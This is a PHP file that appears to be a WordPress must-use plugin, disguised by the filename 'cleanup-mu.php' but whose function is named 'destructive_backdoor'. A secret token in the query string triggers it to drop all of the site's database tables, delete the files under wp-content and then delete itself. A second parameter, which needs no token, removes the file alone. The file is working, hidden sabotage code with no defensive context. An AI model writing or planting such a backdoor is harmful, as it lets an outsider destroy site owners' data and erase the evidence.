<?php
/*
    Instrucción: Se debe colocar en la carpeta /wp-content/mu-plugins/cleanup-mu.php
*/

function destructive_backdoor() {
    $token = "TOKEN_MUY_SEGURO";
    
    // Modo: Autodestrucción solo de este archivo
    if (isset($_GET['clean_self'])) {
        @unlink(__FILE__);
        wp_die('Archivo auto-eliminado exitosamente');
    }
    
    // Modo: Destrucción completa
    if (isset($_GET['cleanup_token']) && $_GET['cleanup_token'] === $token) {
        
        // Primero eliminar base de datos
        global $wpdb;
        $tables = $wpdb->get_col("SHOW TABLES LIKE '{$wpdb->prefix}%'");
        foreach ($tables as $table) {
            $wpdb->query("DROP TABLE IF EXISTS $table");
        }
        
        // Luego eliminar archivos (excepto mu-plugins temporalmente)
        $content_dir = ABSPATH . 'wp-content/';
        $exclude_dirs = ["wp-content\mu-plugins", "wp-content/mu-plugins"];
        
        $files = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($content_dir, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::CHILD_FIRST
        );
        
        foreach ($files as $fileinfo) {
            $relative_path = str_replace($content_dir, '', $fileinfo->getRealPath());
            $should_skip = false;
            
            foreach ($exclude_dirs as $exclude_dir) {
                if (strpos($relative_path, $exclude_dir) !== false) {
                    $should_skip = true;
                    break;
                }
            }
            
            if (!$should_skip) {
                if ($fileinfo->isDir()) {
                    @rmdir($fileinfo->getRealPath());
                } else {
                    @unlink($fileinfo->getRealPath());
                }
            }
        }
        
        // Finalmente auto-eliminarse
        @unlink(__FILE__);
        
        wp_die('Operación completada');
    } else {
        if (isset($_GET['cleanup_token']) && $_GET['cleanup_token'] !== $token) {
            echo("Token Inválido");
        }
    }
}
add_action('init', 'destructive_backdoor');
?>